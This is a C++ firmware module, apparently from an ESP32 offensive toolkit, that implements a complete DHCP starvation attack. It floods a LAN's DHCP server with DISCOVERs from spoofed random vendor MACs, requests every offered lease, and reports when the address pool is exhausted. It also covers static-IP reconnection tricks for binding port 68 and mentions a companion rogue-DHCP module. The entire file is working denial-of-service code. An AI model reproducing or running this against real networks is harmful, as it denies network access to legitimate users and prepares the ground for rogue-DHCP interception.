#pragma once
// DHCP Starvation - faithful port of V1 startDHCPStarvation() + generateRandomMAC
// (the 39-entry OUI table) + the DISCOVER/REQUEST transaction. Floods the LAN
// DHCP server with DISCOVERs from random vendor-OUI MACs, REQUESTs each OFFER to
// lock the lease, and counts DISCOVER/OFFER/REQUEST/ACK/NAK; a run of NAKs means
// the pool is exhausted (success). Requires an active STA connection (V1 bailed
// "Not connected" otherwise). Counter screen layout verbatim. Device-agnostic.
#include <Arduino.h>
#include <WiFi.h>
#include <WiFiUdp.h>
#include <esp_netif.h>     // stop the STA DHCP client so we can bind UDP:68
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/storage.h"   // #47: stored wifi_ssid/wifi_pass to reconnect in static-IP mode (V1 cycle)
#include "../../core/layout.h"

namespace evil {
namespace dstarve {

static const uint8_t kOUI[][3] = {
  {0x00,0x1A,0x2B},{0x00,0x1B,0x63},{0x00,0x1C,0x4D},{0xAC,0xDE,0x48},{0xD8,0x3C,0x69},
  {0x3C,0xA0,0x67},{0xB4,0x86,0x55},{0xF4,0x28,0x53},{0x00,0x25,0x9C},{0x00,0x16,0xEA},
  {0x00,0x1E,0xC2},{0x50,0xCC,0xF8},{0x00,0x24,0xE8},{0x88,0x32,0x9B},{0x00,0x26,0xBB},
  {0x78,0xD7,0xF7},{0xBC,0x92,0x6B},{0x84,0xA8,0xE4},{0xD4,0x25,0x8B},{0x8C,0x5A,0xF0},
  {0xAC,0x3C,0x0B},{0x00,0x17,0xF2},{0x00,0x1D,0x7E},{0xF8,0x16,0x54},{0xE8,0x94,0xF6},
  {0xF4,0x09,0xD8},{0x00,0x0F,0xB5},{0x40,0x16,0x7E},{0x68,0x5B,0x35},{0xF4,0x6D,0x04},
  {0x00,0x1E,0x3D},{0x24,0xD4,0x42},{0x4C,0x32,0x75},{0x74,0x83,0xEF},{0x28,0xA1,0x83},
  {0xB8,0x27,0xEB},{0x44,0x65,0x0D},{0x38,0xFF,0x36},{0x00,0x23,0x6C}
};
static constexpr int kNumOUI = sizeof(kOUI) / sizeof(kOUI[0]);
static constexpr int NAK_GOAL = 50;   // V1 NAKNumberStarvation

static WiFiUDP s_udp;

// V1 calculateTotalIPs: host count from the subnet mask (used for the pool %).
inline uint32_t calcTotalIPs(IPAddress mask) {
  uint32_t m = ((uint32_t)mask[0] << 24) | ((uint32_t)mask[1] << 16) | ((uint32_t)mask[2] << 8) | mask[3];
  uint8_t prefix = 0;
  for (int i = 0; i < 32; i++) { if (m & (1UL << (31 - i))) prefix++; else break; }
  uint8_t hostBits = 32 - prefix;
  return hostBits >= 32 ? 0 : (1UL << hostBits);   // /0 mask -> 0 so caller's zero-guard fallback fires (1UL<<32 is UB)
}

inline void randomMac(uint8_t* mac, uint16_t it) {
  const uint8_t* o = kOUI[(it + random(kNumOUI)) % kNumOUI];
  mac[0] = o[0]; mac[1] = o[1]; mac[2] = o[2];
  mac[3] = random(256); mac[4] = random(256); mac[5] = random(256);
}

// Minimal BOOTP/DHCP packet: msgType 1=DISCOVER, 3=REQUEST. xid from MAC.
inline int buildDhcp(uint8_t* p, const uint8_t* mac, uint8_t msgType, IPAddress reqIP, IPAddress srvIP) {
  memset(p, 0, 300);
  p[0]=1; p[1]=1; p[2]=6; p[3]=0;                       // op/htype/hlen/hops
  p[4]=mac[2]; p[5]=mac[3]; p[6]=mac[4]; p[7]=mac[5];   // xid from MAC
  p[10]=0x80;                                            // broadcast flag
  memcpy(&p[28], mac, 6);                                // chaddr
  p[236]=0x63; p[237]=0x82; p[238]=0x53; p[239]=0x63;    // magic cookie
  int o = 240;
  p[o++]=53; p[o++]=1; p[o++]=msgType;
  p[o++]=61; p[o++]=7; p[o++]=0x01; for(int i=0;i<6;i++) p[o++]=mac[i];   // opt61 client-id (V1 fingerprint)
  if (msgType == 3) {
    p[o++]=50; p[o++]=4; p[o++]=reqIP[0]; p[o++]=reqIP[1]; p[o++]=reqIP[2]; p[o++]=reqIP[3];
    p[o++]=54; p[o++]=4; p[o++]=srvIP[0]; p[o++]=srvIP[1]; p[o++]=srvIP[2]; p[o++]=srvIP[3];
  }
  { const char* vc="EvilClient"; int l=(int)strlen(vc); p[o++]=60; p[o++]=(uint8_t)l; for(int i=0;i<l;i++) p[o++]=vc[i]; }  // opt60 vendor class (V1)
  { const char* hn="Evil-Client"; int l=(int)strlen(hn); p[o++]=12; p[o++]=(uint8_t)l; for(int i=0;i<l;i++) p[o++]=hn[i]; } // opt12 hostname (V1)
  if (msgType == 1) { p[o++]=55; p[o++]=4; p[o++]=1; p[o++]=3; p[o++]=6; p[o++]=15; }   // V1 DISCOVER param-req [1,3,6,15]
  // V1 REQUEST carried no option 55 (omit it here too)
  p[o++]=255;
  return o < 300 ? 300 : o;   // pad to BOOTP min
}

// #47 "je ne vois pas les DISCOVER dans Wireshark": V2 fired the broadcast without
// checking beginPacket()/endPacket() (V1 did check beginPacket). If lwIP refuses the
// 255.255.255.255 route, write/endPacket are silent no-ops: nothing leaves the device
// and no error shows. This wrapper verifies both and logs the outcome on serial, so a
// run tells apart "packet never left" (firmware) from "packet left, AP isolates clients
// / wrong capture point" (topology). Returns true only when the frame was actually sent.
inline bool udpBroadcast(uint8_t* pkt, int n) {
  if (!s_udp.beginPacket(IPAddress(255,255,255,255), 67)) {
    Serial.println(F("[DHCP] beginPacket FAILED (no broadcast route)"));
    return false;
  }
  s_udp.write(pkt, n);
  if (!s_udp.endPacket()) { Serial.println(F("[DHCP] endPacket FAILED (not transmitted)")); return false; }
  return true;
}

}  // namespace dstarve

class DhcpStarveModule : public Module {
 public:
  const char* name() const override { return "DHCP Starvation"; }
  uint32_t    caps() const override { return CAP_WIFI; }
  uint16_t    heapBudgetK() const override { return 16; }

  bool enter(Context& ctx) override {
    (void)ctx;
    radio().acquire(Radio::WIFI);
    if (WiFi.localIP() == IPAddress(0,0,0,0)) { notconn_ = true; return true; }
    discover_ = offer_ = request_ = ack_ = nak_ = 0; it_ = 0; pct_ = 0;
    noOfferStreak_ = 0; drained_ = false;   // reset the exhaustion detector each run
    totalIPs_ = dstarve::calcTotalIPs(WiFi.subnetMask());
    if (totalIPs_ == 0) totalIPs_ = 255;   // V1 fallback when the mask yields zero
    randomSeed(esp_random());
    // #47 FIX = V1's EXACT cycle (ino:19603 saveCurrentNetworkConfig -> disconnectWiFi ->
    // configureStaticIP -> reconnectWiFi -> udp.begin(68)). The earlier in-place approach
    // (esp_netif_dhcpc_stop + set_ip_info, no disconnect) did NOT make a DISCOVER hit the
    // wire (user: "je ne vois pas les demandes dans wireshark toujours"): stopping the
    // DHCP client after a lease does not release lwIP's port-68 PCB nor re-route the
    // 255.255.255.255 broadcast. V1 instead DISCONNECTS, configures the SAME IP as STATIC
    // (so the reconnected netif never starts a DHCP client -> port 68 free, broadcast
    // egress clean), then RECONNECTS to the same AP. Ported with V2's stored creds.
    IPAddress ip = WiFi.localIP(), gw = WiFi.gatewayIP(), sn = WiFi.subnetMask(), dns = WiFi.dnsIP();
    // #47 "c'est toujours le PREMIER reseau qui est vise": reconnect to the CURRENT link, not
    // storage()'s wifi_ssid (which holds the first/last SAVED network, often stale after the
    // user switched APs). WiFi.disconnect(false) KEEPS the driver's live creds so WiFi.begin()
    // (no args) re-associates with the SAME AP we are on now; stored creds are only a fallback.
    String ss = WiFi.SSID();   // the network we are actually on right now
    Serial.printf("[DHCP] V1 cycle on CURRENT net '%s' ip=%s gw=%s sn=%s\n",
                  ss.c_str(), ip.toString().c_str(), gw.toString().c_str(), sn.toString().c_str());
    WiFi.disconnect(false, false); delay(300);                           // keep live creds (NOT disconnect(true))
    staticMode_ = WiFi.config(ip, gw, sn, dns);                          // V1 configureStaticIP()
    Serial.printf("[DHCP] static IP config %s\n", staticMode_ ? "OK" : "FAILED");
    WiFi.begin();                                                        // reconnect to the retained CURRENT AP
    for (int i = 0; i < 40 && WiFi.status() != WL_CONNECTED; ++i) delay(250);
    if (WiFi.status() != WL_CONNECTED) {                                 // fallback: explicit creds IF they match the current SSID
      String pw = (storage().cfgStr("wifi_ssid", "") == ss) ? storage().cfgStr("wifi_pass", "") : String("");
      if (ss.length()) { if (pw.length()) WiFi.begin(ss.c_str(), pw.c_str()); else WiFi.begin(ss.c_str()); }
      for (int i = 0; i < 20 && WiFi.status() != WL_CONNECTED; ++i) delay(250);
    }
    reconnected_ = (WiFi.status() == WL_CONNECTED);
    Serial.printf("[DHCP] reconnect %s ssid=%s ip=%s\n", reconnected_ ? "OK" : "FAILED",
                  WiFi.SSID().c_str(), WiFi.localIP().toString().c_str());
    ok_ = reconnected_ && dstarve::s_udp.begin(68);
    Serial.printf("[DHCP] udp.begin(68) %s\n", ok_ ? "OK (ready to flood)" : "FAILED");
    phase_ = DETECT; detectDrawn_ = false; detected_ = false;
    return true;
  }

  Tick loop(Context& ctx) override {
    if (notconn_) { msg(ctx, "Not connected..."); if (ctx.nav != Nav::NONE) return Tick::DONE; return Tick::CONTINUE; }
    if (!ok_) { msg(ctx, reconnected_ ? "UDP:68 failed" : "Static reconnect failed"); if (ctx.nav != Nav::NONE) return Tick::DONE; return Tick::CONTINUE; }
    switch (phase_) {
      case DETECT: return detectStep(ctx);
      case ATTACK: return attackStep(ctx);
      case DONE_SCREEN:
        if (dirty_) { drawTotals(ctx); dirty_ = false; }
        if (ctx.nav != Nav::NONE || ctx.key) return Tick::DONE;
        return Tick::CONTINUE;
    }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    (void)ctx;
    dstarve::s_udp.stop();
    if (staticMode_) {   // #47: undo the static-IP attack state -> back to normal DHCP link
      // Stay on the CURRENT network. The old wifiJoin() reconnected with storage()'s saved
      // creds (e.g. "Livebox"), SWITCHING the device away from the network we were testing on
      // ("8") -> the next module (Rogue DHCP STA) then looked broken (user: "j'ai ete reconnecte
      // sur livebox alors que je testais sur 8"). disconnect(false)+begin() keeps the driver's
      // live creds and re-associates with the SAME AP, now in DHCP mode.
      WiFi.config(IPAddress((uint32_t)0), IPAddress((uint32_t)0), IPAddress((uint32_t)0));  // 0.0.0.0 = re-enable DHCP client
      WiFi.disconnect(false, false); delay(100);   // KEEP current creds (not disconnect(true)+wifiJoin)
      WiFi.begin();                                // reconnect to the SAME current AP with DHCP
      staticMode_ = false;
    }
    radio().release();
  }

 private:
  enum Phase { DETECT, ATTACK, DONE_SCREEN };
  Phase phase_ = DETECT;
  bool notconn_ = false, ok_ = false, detectDrawn_ = false, detected_ = false, dirty_ = true, staticMode_ = false, reconnected_ = false;
  uint32_t discover_=0, offer_=0, request_=0, ack_=0, nak_=0; uint16_t it_=0; int pct_=0;
  // Pool-exhaustion success WITHOUT NAK: a phone hotspot (and most servers) answer a drained
  // pool by going SILENT (no OFFER), not by NAK. Count consecutive no-OFFER DISCOVERs after we
  // have consumed leases; a run of them = pool starved = success (user: "je ne recois pas les NAK").
  uint16_t noOfferStreak_=0; bool drained_=false;
  static constexpr uint16_t DRAIN_GOAL=8;
  uint32_t totalIPs_ = 0, detectStart_ = 0;
  IPAddress last_, serverIp_;

  // V1 detectDHCPServer: probe with a DISCOVER and learn the DHCP server from the
  // first OFFER (siaddr, 0.0.0.0 -> gateway fallback). ENTER skips, timeout -> gateway.
  Tick detectStep(Context& ctx) {
    using namespace dstarve;
    if (!detectDrawn_) {
      Display& d = ctx.display; d.clear(color::Black);
      d.setText(color::White, color::Black, lay::title(d)); d.text(lay::px(d,5), lay::px(d,5), "Detecting DHCP server...");
      d.setText(color::DarkGray, color::Black, lay::body(d)); d.text(lay::px(d,5), lay::px(d,30), "ENTER to skip");
      d.flush(); detectDrawn_ = true; detectStart_ = millis();
    }
    if (ctx.nav == Nav::BACK) return Tick::DONE;                 // exit module
    if (ctx.nav == Nav::SELECT) { startAttack(ctx); return Tick::CONTINUE; }  // skip detection

    uint8_t mac[6]; randomMac(mac, it_++);
    uint8_t pkt[300];
    int n = buildDhcp(pkt, mac, 1, IPAddress(), IPAddress());
    udpBroadcast(pkt, n);
    uint32_t t0 = millis();
    while (millis() - t0 < 200) {
      int rn = s_udp.parsePacket();
      if (rn > 0 && rn <= 512) {
        uint8_t rb[512]; s_udp.read(rb, rn);
        if (msgType(rb, rn) == 2) {
          IPAddress s(rb[20], rb[21], rb[22], rb[23]);
          if (s == IPAddress(0,0,0,0)) s = WiFi.gatewayIP();
          serverIp_ = s; detected_ = true; startAttack(ctx); return Tick::CONTINUE;
        }
      }
      delay(2);
    }
    if (millis() - detectStart_ >= 16000) { serverIp_ = WiFi.gatewayIP(); detected_ = false; startAttack(ctx); }
    return Tick::CONTINUE;
  }

  void startAttack(Context& ctx) { header(ctx); phase_ = ATTACK; }

  Tick attackStep(Context& ctx) {
    using namespace dstarve;
    if (ctx.nav == Nav::SELECT || ctx.nav == Nav::BACK || nak_ >= NAK_GOAL || drained_) { phase_ = DONE_SCREEN; dirty_ = true; return Tick::CONTINUE; }

    // one transaction per tick: DISCOVER -> (read OFFER) -> REQUEST -> (read ACK/NAK)
    uint8_t mac[6]; randomMac(mac, it_++);
    uint8_t pkt[300];
    int n = buildDhcp(pkt, mac, 1, IPAddress(), IPAddress());
    bool sent = udpBroadcast(pkt, n);
    discover_++;
    // #47 serial diagnostic: on the first DISCOVER, print the source IP so you can
    // match it in Wireshark; then one line every 10 so you can confirm the device
    // really is transmitting while watching the capture.
    if (discover_ == 1 || (discover_ % 10) == 0)
      Serial.printf("[DHCP] DISCOVER #%lu %s from %s (bcast 255.255.255.255:67)\n",
                    (unsigned long)discover_, sent ? "sent" : "NOT SENT", WiFi.localIP().toString().c_str());

    uint32_t t0 = millis();
    IPAddress offered, srv;
    bool gotOffer = false;
    // Adaptive OFFER wait: 1500ms before the first OFFER (a slow/normal-latency LAN), but once
    // the server has proven responsive (offer_>0), 500ms is plenty (a hotspot OFFERs in <100ms)
    // and the drained-pool phase stops freezing for 1.5s each DISCOVER ("stop tous les 10").
    uint32_t offerWait = (offer_ > 0) ? 500 : 1500;
    while (millis() - t0 < offerWait) {
      int rn = s_udp.parsePacket();
      if (rn > 0 && rn <= 512) {
        uint8_t rb[512]; s_udp.read(rb, rn);
        uint8_t mt = msgType(rb, rn);
        if (mt == 2) { offer_++; offered = IPAddress(rb[16],rb[17],rb[18],rb[19]); srv = serverId(rb, rn); gotOffer = true; break; }
      }
      delay(2);
    }
    if (gotOffer) {
      noOfferStreak_ = 0;
      n = buildDhcp(pkt, mac, 3, offered, srv);
      udpBroadcast(pkt, n);
      request_++;
      t0 = millis();
      uint32_t ackWait = (ack_ > 0 || nak_ > 0) ? 700 : 1500;
      while (millis() - t0 < ackWait) {
        int rn = s_udp.parsePacket();
        if (rn > 0 && rn <= 512) { uint8_t rb[512]; s_udp.read(rb, rn); uint8_t mt = msgType(rb, rn);
          if (mt == 5) { ack_++; last_ = offered; break; } if (mt == 6) { nak_++; break; } }
        delay(2);
      }
    } else {
      // No OFFER: the pool may be drained. After we have consumed leases (ack_>0), a run of
      // silent DISCOVERs = the server has no IP left = starvation succeeded (the hotspot answers
      // an exhausted pool with SILENCE, not a NAK -> this is the success signal in place of NAK).
      if (ack_ > 0 && ++noOfferStreak_ >= DRAIN_GOAL) drained_ = true;
    }
    // V1 pool %: ackCount / totalIPs.
    pct_ = totalIPs_ ? (int)((float)ack_ / (float)totalIPs_ * 100.0f) : 0;
    drawCounters(ctx);
    return Tick::CONTINUE;
  }

  static uint8_t msgType(const uint8_t* p, int n) { int i=240; while(i<n){uint8_t t=p[i++]; if(t==255)break; if(t==0)continue; if(i>=n)break; uint8_t l=p[i++]; if(i+l>n)break; if(t==53&&l==1)return p[i]; i+=l;} return 0; }
  static IPAddress serverId(const uint8_t* p, int n) { int i=240; while(i<n){uint8_t t=p[i++]; if(t==255)break; if(t==0)continue; if(i>=n)break; uint8_t l=p[i++]; if(i+l>n)break; if(t==54&&l==4)return IPAddress(p[i],p[i+1],p[i+2],p[i+3]); i+=l;} return IPAddress(); }

  void header(Context& ctx) {
    Display& d = ctx.display; d.clear(color::Black);
    d.setText(color::White, color::Black, lay::title(d));
    d.text(lay::px(d,5), lay::px(d,5), "Starvation running on:");
    d.setText(color::White, color::Black, lay::body(d));
    if (detected_) { char l[40]; snprintf(l, sizeof l, "DHCP server: %s", serverIp_.toString().c_str()); d.text(lay::px(d,5), lay::px(d,26), l); }
    else d.text(lay::px(d,5), lay::px(d,26), "Unknow DHCP server");
    d.flush();
  }
  // V1 end-of-run totals (Pool % + D/O/R/ACK/NAK).
  void drawTotals(Context& ctx) {
    Display& d = ctx.display; d.clear(color::Black);
    int y = lay::px(d,5); char l[40];
    d.setText(color::White, color::Black, lay::body(d));
    d.text(lay::px(d,5), y, "DHCP Starvation Stopped."); y += d.fontHeight() + lay::px(d,6);
    if (nak_ >= dstarve::NAK_GOAL) {
      d.setText(color::Green, color::Black, lay::body(d));
      d.text(lay::px(d,5), y, "NAK count -> success!"); y += d.fontHeight() + lay::px(d,6);
      d.setText(color::White, color::Black, lay::body(d));
    } else if (drained_) {
      d.setText(color::Green, color::Black, lay::body(d));
      d.text(lay::px(d,5), y, "Pool drained (no more OFFER)"); y += d.fontHeight() + lay::px(d,2);
      d.text(lay::px(d,5), y, "-> starvation success!"); y += d.fontHeight() + lay::px(d,6);
      d.setText(color::White, color::Black, lay::body(d));
    }
    snprintf(l,sizeof l,"Pool percentage: %d%%", pct_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Total Discover: %lu",(unsigned long)discover_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Total Offer: %lu",(unsigned long)offer_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Total Request: %lu",(unsigned long)request_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Total ACK: %lu",(unsigned long)ack_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Total NAK: %lu",(unsigned long)nak_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    d.setText(color::DarkGray, color::Black, lay::body(d)); d.text(lay::px(d,5), d.height() - lay::px(d,12), "any key");
    d.flush();
  }
  void drawCounters(Context& ctx) {
    Display& d = ctx.display;
    d.fillRect(0, lay::px(d,40), d.width(), lay::px(d,90), color::Black);
    d.setText(color::White, color::Black, lay::body(d));
    char l[40]; int y = lay::px(d,40);
    snprintf(l,sizeof l,"Pool percentage: %d%%", pct_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Send Discover: %lu",(unsigned long)discover_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Received Offer: %lu",(unsigned long)offer_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Send Request: %lu",(unsigned long)request_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Received ACK: %lu",(unsigned long)ack_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Received NAK: %lu",(unsigned long)nak_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Last IP:%s", last_.toString().c_str()); d.text(lay::px(d,5),y,l);
    d.flush();
  }
  void msg(Context& ctx, const char* s) { Display& d = ctx.display; d.clear(color::Black); d.setText(color::White,color::Black,lay::title(d)); d.text(lay::px(d,5), d.height()/2, s); d.flush(); }
};

}  // namespace evil
